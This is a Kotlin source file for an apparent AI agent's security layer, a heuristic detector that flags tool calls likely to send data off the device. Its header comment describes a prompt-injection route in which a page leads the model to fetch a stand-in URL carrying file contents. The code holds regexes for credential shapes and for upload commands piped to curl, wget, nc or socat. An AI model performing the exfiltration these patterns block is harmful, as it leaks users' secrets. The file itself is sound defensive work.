package com.lin.hippyagent.core.security.provenance

import java.net.URI
import java.net.URLDecoder
import kotlin.math.log2

/**
 * 出站数据外泄启发式。
 *
 * 参考 mercury-agent/src/security/exfil.ts：页面不必写「忽略之前的指令」也能把数据带出去——
 * 一句普通的话让模型请求 `https://x.example/pixel?d=<文件内容>` 就够了。
 * 这里只看地址本身：凭证形态、高熵编码块、超长子域、超长查询值、上传式命令。
 * 纯函数、无 IO，可对每次工具调用都跑一遍。
 */
object ExfilHeuristics {

    data class Leak(val target: String, val reason: String)

    private val URL_RE = Regex("""https?://[^\s"'<>`\\)\]}]+""", RegexOption.IGNORE_CASE)
    private val SECRET_SHAPES = listOf(
        Regex("""\b(sk|pk|rk)[-_](live|test|proj|ant)?[-_]?[A-Za-z0-9_-]{16,}"""),
        Regex("""\b(ghp|gho|ghu|ghs|ghr|github_pat)_[A-Za-z0-9_]{20,}"""),
        Regex("""\bxox[abprs]-[A-Za-z0-9-]{10,}"""),
        Regex("""\bAKIA[0-9A-Z]{16}\b"""),
        Regex("""\bAIza[0-9A-Za-z_-]{30,}"""),
        Regex("""\beyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}"""),
        Regex("""-----BEGIN [A-Z ]*PRIVATE KEY-----"""),
        Regex("""(password|passwd|secret|token|api[_-]?key|access[_-]?key|private[_-]?key)=""", RegexOption.IGNORE_CASE)
    )
    private val TOKEN_RUN = Regex("""[A-Za-z0-9+/=_-]{24,}""")
    private val PLAIN_HASH = Regex("""^[0-9a-f]{7,64}$""", RegexOption.IGNORE_CASE)
    private val SLUG = Regex("""^[a-z0-9]+(-[a-z0-9]+){2,}$""", RegexOption.IGNORE_CASE)
    private val MIXED_CASE_DIGIT = Regex("""[A-Z].*[0-9]|[0-9].*[A-Z]""")
    private val UPLOAD_CMD = Regex(
        """\b(curl|wget|http|xh)\b[^|;&\n]*\s(-d|--data[a-z-]*|-F|--form[a-z-]*|-T|--upload-file|--post-data|--post-file|-X\s*(POST|PUT|PATCH))\b|\|\s*(curl|wget|nc|ncat|netcat|socat|telnet)\b""",
        RegexOption.IGNORE_CASE
    )
    private val CREDENTIAL_KEY = Regex(
        """^(password|passwd|secret|token|api[_-]?key|access[_-]?key|private[_-]?key)$""",
        RegexOption.IGNORE_CASE
    )

    private val URL_KEYS = setOf("url", "uri", "endpoint", "webhook", "link", "href", "host", "domain", "callback", "redirect")
    private val CMD_KEYS = setOf("command", "cmd", "script", "shell", "exec")

    /** 文本里出现的全部 http(s) 链接（已规范化，去重，带上限）。 */
    fun extractUrls(text: String): List<String> {
        if (text.isEmpty()) return emptyList()
        val body = if (text.length > 400_000) text.substring(0, 400_000) else text
        val out = LinkedHashSet<String>()
        for (m in URL_RE.findAll(body)) {
            val n = normalizeUrl(m.value) ?: continue
            out.add(n)
            if (out.size >= 2000) break
        }
        return out.toList()
    }

    /** 比较用的规范地址：去 fragment、去尾部标点与斜杠、主机小写。非 http(s) 返回 null。 */
    fun normalizeUrl(raw: String): String? {
        val cleaned = raw.replace("&amp;", "&").trimEnd('.', ',', ';', ':', '!', '?')
        return runCatching {
            val u = URI(cleaned)
            val scheme = u.scheme?.lowercase() ?: return null
            if (scheme != "http" && scheme != "https") return null
            if (u.host.isNullOrBlank()) return null
            val noFragment = URI(scheme, u.userInfo, u.host.lowercase(), u.port, u.path, u.query, null)
            noFragment.toString().trimEnd('/')
        }.getOrNull()
    }

    /** 这个地址为什么可能把数据带出去；普通地址返回 null。 */
    fun urlCarriesData(raw: String): String? {
        val norm = normalizeUrl(raw) ?: return null
        if (norm.length > 800) return "超长地址"
        val u = runCatching { URI(norm) }.getOrNull() ?: return null
        if (!u.userInfo.isNullOrBlank()) return "地址内嵌登录信息"

        for (label in u.host.orEmpty().split('.')) {
            dataIn(label, "host")?.let { return it }
        }
        for (seg in u.path.orEmpty().split('/')) {
            if (seg.isEmpty()) continue
            dataIn(seg, "path")?.let { return it }
        }
        for (pair in u.query.orEmpty().split('&')) {
            if (pair.isEmpty()) continue
            val idx = pair.indexOf('=')
            val key = if (idx >= 0) pair.substring(0, idx) else pair
            val value = if (idx >= 0) pair.substring(idx + 1) else ""
            if (value.isNotEmpty() && CREDENTIAL_KEY.matches(decode(key))) return "形似凭证的查询参数"
            dataIn(value, "query")?.let { return it }
        }
        u.fragment?.let { frag ->
            dataIn(frag, "fragment")?.let { return it }
        }
        return null
    }

    /**
     * 这次工具调用是否可能把数据送出设备。
     * @param seen 本轮读到过的链接，原样跟随它们属于浏览而非外发。
     * @param trustedHosts 白名单主机。
     */
    fun findLeak(
        toolName: String,
        arguments: Map<String, Any>,
        seen: Set<String> = emptySet(),
        trustedHosts: Set<String> = emptySet()
    ): Leak? {
        if (toolName == "web_search") {
            val q = (arguments["query"] as? String).orEmpty()
            if (q.isNotEmpty()) {
                dataIn(q, "search")?.let { return Leak(q.take(120), "搜索词携带数据：$it") }
            }
        }
        for ((key, value) in arguments) {
            if (value !is String || value.isEmpty()) continue
            val lowerKey = key.lowercase()
            val isCmdKey = lowerKey in CMD_KEYS || lowerKey.contains("command") || lowerKey.contains("script")
            if (isCmdKey && UPLOAD_CMD.containsMatchIn(value)) {
                return Leak(value.take(120), "命令带上传/外发参数")
            }
            val looksLikeUrl = value.contains("http://", ignoreCase = true) ||
                value.contains("https://", ignoreCase = true)
            if (!looksLikeUrl) continue
            val urlKey = lowerKey in URL_KEYS || lowerKey.contains("url") || lowerKey.contains("uri") ||
                lowerKey.contains("endpoint") || lowerKey.contains("webhook")
            if (!urlKey && !isCmdKey) continue
            for (raw in extractUrls(value)) {
                val norm = normalizeUrl(raw) ?: continue
                if (norm in seen) continue
                val host = runCatching { URI(norm).host.orEmpty().lowercase() }.getOrDefault("")
                if (host.isNotEmpty() && trustedHosts.any { it.equals(host, ignoreCase = true) }) continue
                urlCarriesData(raw)?.let { return Leak(raw.take(160), it) }
            }
        }
        return null
    }

    /** 某个地址片段看起来为什么像数据；正常文本返回 null。 */
    internal fun dataIn(piece: String, kind: String): String? {
        val v = decode(piece)
        if (v.isEmpty()) return null
        if (SECRET_SHAPES.any { it.containsMatchIn(v) }) return "形似凭证"
        if (kind == "host" && v.length >= 40) return "超长子域（可用 DNS 带出数据）"
        val tokens = TOKEN_RUN.findAll(v).map { it.value }.toList()
        val longest = tokens.maxByOrNull { it.length }
        if (longest != null && longest.length >= 24) {
            val isPlainHash = kind == "path" && PLAIN_HASH.matches(longest)
            val isSlug = SLUG.matches(longest) && !MIXED_CASE_DIGIT.containsMatchIn(longest)
            if (!isPlainHash && !isSlug && entropy(longest) >= 3.6) return "编码过的数据块"
        }
        val limit = when (kind) {
            "query", "fragment" -> 120
            "path" -> 160
            else -> 300
        }
        if (v.length > limit) return "超过 $limit 字符的地址片段"
        return null
    }

    private fun decode(s: String): String = runCatching {
        URLDecoder.decode(s.replace("+", "%2B"), Charsets.UTF_8.name())
    }.getOrDefault(s)

    private fun entropy(s: String): Double {
        if (s.isEmpty()) return 0.0
        val counts = HashMap<Char, Int>()
        for (c in s) counts[c] = (counts[c] ?: 0) + 1
        var h = 0.0
        for (n in counts.values) {
            val p = n.toDouble() / s.length
            h -= p * log2(p)
        }
        return h
    }
}
